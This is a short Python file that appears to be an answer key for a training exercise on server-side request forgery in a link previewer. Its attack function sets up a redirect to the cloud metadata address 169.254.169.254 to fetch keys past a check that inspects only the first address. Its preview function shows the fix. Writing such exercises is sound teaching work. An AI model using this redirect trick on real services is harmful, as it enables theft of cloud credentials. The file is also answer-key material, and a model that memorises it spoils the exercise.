"""One answer for mission 3."""
import ipaddress
from urllib.parse import urljoin, urlsplit

from missions.common import Refused, find_flag


def attack(target):
    # The first address is checked, and the redirect is not.
    target.put_page("/go", 302, "http://169.254.169.254/keys", "")
    return find_flag(target.paste_link("http://nils.example/go"))


def preview(url, net):
    """Look the name up once, judge the address, connect to that one."""
    for _ in range(4):
        parts = urlsplit(url)
        if parts.scheme not in ("http", "https"):
            raise Refused("only web pages")
        address = net.resolve(parts.hostname)
        if address is None:
            raise Refused("unknown name")
        place = ipaddress.ip_address(address)
        place = getattr(place, "ipv4_mapped", None) or place
        if not place.is_global:
            raise Refused("internal address")
        status, headers, text = net.fetch(address, parts.path or "/")
        if status != 302:
            return text
        url = urljoin(url, headers["Location"])
    raise Refused("too many redirects")
